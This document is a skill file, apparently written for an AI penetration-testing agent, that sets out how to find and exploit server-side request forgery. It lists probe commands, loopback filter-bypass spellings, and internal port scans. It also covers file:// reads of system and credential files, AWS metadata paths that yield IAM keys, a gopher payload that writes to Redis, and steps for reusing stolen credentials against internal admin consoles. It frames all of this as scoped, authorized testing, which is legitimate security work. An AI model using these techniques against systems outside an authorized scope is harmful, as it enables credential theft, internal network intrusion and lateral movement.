---
name: web-ssrf
description: Confirm and exploit server-side request forgery where a parameter makes the application fetch a URL (webhook, import, export, preview, image or PDF fetcher, link checker, proxy, avatar from URL). Probes loopback spellings and filter bypasses, internal ports, local files through file://, cloud metadata and alternative schemes, can start a callback listener, and drives the next step from internal services or leaked credentials.
---

# Server-Side Request Forgery

The application's network position is the asset: loopback-only admin ports, internal services without authentication, cloud metadata. `ssrf_probe.py` sends one request per probe and classifies the answers, so you see which destinations the server reaches and which spellings a filter lets through.

## Before you run

1. The target must be inside the task scope. Internal addresses reached through the server are part of the engagement when the scope says so; record everything you learn about them.
2. Request files are raw HTTP; the placeholder `{url}` marks the destination (URL-encoded in the path, raw in the body; `{url_form}` form-encodes, `{url_json}` escapes for JSON).
3. TLS certificates are not verified by default; add `--verify` to enforce them.

## 1. Find the parameter

Names: `url`, `link`, `target`, `dest`, `redirect`, `feed`, `rss`, `webhook`, `callback`, `avatar`, `image`, `img`, `src`, `file`, `path`, `host`, `proxy`, `fetch`, `load`, `remote`, `next`. Features: URL importers, "load image from URL", PDF or screenshot generators, link previewers, webhook testers, RSS readers, file fetchers for "import from URL", proxy endpoints (`/proxy?url=`), SSRF-prone integrations (Slack, Jira webhooks).

## 2. Probe

```bash
python3 ${SKILL_DIR}/scripts/ssrf_probe.py --request-file fetch.txt --listen 18090
python3 ${SKILL_DIR}/scripts/ssrf_probe.py --request-file fetch.txt --sets loops,ports --ports 22,80,443,8080,8443,9000,6379,3306,5432,27017,9200,11211,5000,8000 --delay 0.1
python3 ${SKILL_DIR}/scripts/ssrf_probe.py --request-file fetch.txt --sets files,metadata
```

`fetch.txt`:

```
GET /fetch?url={url} HTTP/1.1
Host: host.example.com
```

| Option | Meaning |
|---|---|
| `--request-file` | the request with the `{url}` placeholder |
| `--sets` | `loops` (loopback spellings), `ports` (internal ports on 127.0.0.1), `files` (`file://` reads), `metadata` (AWS, GCP, Azure, Alibaba, Oracle), `schemes` (gopher, dict, ftp, php filter), `callback` (needs `--listen`); default all but callback |
| `--ports` | internal ports for the `ports` set (default 22, 80, 443, 3306, 6379, 8080, 9000) |
| `--listen PORT` | starts a listener on the worker and makes the server fetch `http://<worker>:PORT/ssrf-<nonce>`; a hit proves the request even when the response shows nothing |
| `--delay` / `--timeout` | seconds between requests / per request (default 0.2 / 15) |

Verdicts: `fetched` (the server made the request and returned content), `refused` (the connection attempt reached a closed port: loopback reachable), `timeout` (filtered or slow), `exposed` (a file or metadata marker matched), `blocked` (a filter answered), `error` (the fetcher failed for another reason), `unchanged` (the parameter is ignored).

## 3. Read the result

| Observation | Meaning | Next |
|---|---|---|
| `loop-ipv4` refused or fetched, spellings through `loop-octal` the same | no filter | enumerate `ports` |
| `loop-ipv4` blocked, `loop-decimal`, `loop-hex`, `loop-short`, `loop-ipv6`, `loop-zero`, `loop-octal` fetched or refused | filter bypass (reported in `filter_bypass`) | use the passing spelling for every later probe |
| port `fetched` | an HTTP service answers internally | read the snippet: title, headers, product; fetch its paths (`/`, `/admin`, `/health`, `/metrics`, `/console`, `/swagger.json`, `/actuator`, `/debug/pprof`) one by one |
| port `timeout` on 6379, 3306, 5432, 27017, 11211, 9200 | probably open, non-HTTP or authenticated | the scheme set tells whether gopher or dict pass; with gopher you can speak the protocol (see below) |
| `passwd` or `environ` exposed | `file://` allowed | read `/etc/hosts`, `/proc/net/tcp`, application configuration, `/proc/self/cmdline`, cloud credential files; the content is the evidence |
| metadata `exposed` | the server runs in a cloud | fetch the listed paths: AWS `iam/security-credentials/<role>` (temporary keys), `user-data` (startup scripts with secrets); Azure needs the header `Metadata: true` and GCP `Metadata-Flavor: Google`, so a plain URL fetch usually fails there |
| callback hit | blind but full control over the destination | the response channel is irrelevant; use timing or the internal service's effects |

## 4. Exploit

- **Internal admin interfaces**: loopback-only management consoles (Tomcat manager, Jenkins, Solr, Elasticsearch, Kubernetes dashboard, Actuator, Prometheus, Redis Commander, Docker API on 2375). Fetch them through the SSRF; when the parameter allows methods or bodies (`POST` import, webhook), send state-changing requests to them.
- **Cloud metadata to keys**: AWS IMDSv1 `http://169.254.169.254/latest/meta-data/iam/security-credentials/` lists roles; the role document gives access keys. IMDSv2 needs the `X-aws-ec2-metadata-token` header: look for a way to add headers (some fetchers forward supplied headers) or a redirect-based token leak.
- **gopher**: when the scheme set shows `gopher` fetched, send raw protocol bytes: Redis `SET key value` or `CONFIG SET dir`, Memcached, SMTP, Elasticsearch REST, internal HTTP with a `POST` body (`gopher://127.0.0.1:6379/_SET%20ssrf%20%22yes%22%0d%0a`).
- **file://**: read application source and configuration for credentials (`web.config`, `.env`, `settings.py`, `application.properties`), then reuse them (database, SSH, API).
- **Blind (no response body)**: confirm each destination with the callback listener, map internal ports by response time and error text, and read data through whatever side channel the fetcher exposes (status code, timing, redirect target, error message).

## Write back

- `report_finding`: `vulnclass` `Server-Side Request Forgery`; `severity` critical when cloud credentials or internal admin functions are reachable, high for internal port scanning with `file://` reads, medium for loopback reach without data; `summary` with parameter and the strongest proof; `evidence` = the probe lines, the URL that worked, the file content or internal response snippet, the callback hit; `traffic_refs` for the proof request; `intent_id`.
- `insert_assets`: internal hosts, ports and services learned (`ip`, `service` with `internal: true`), the metadata role names as intelligence.
- `record_fact`: blocked spellings, the fetcher's behaviour (follows redirects, allowed schemes, timeout).
- `record_intelligence`: credentials from metadata, configuration files, internal service banners.

## Rules

- The metadata set takes about 15 seconds (timeouts on non-cloud hosts); the ports set scales with the number of ports × the fetcher's timeout.
- Read from internal services; requests that stop or reconfigure a service are not needed for the finding.
- A filter that blocks `127.0.0.1` is a fact to record with the spellings that pass; the next intent starts from them.
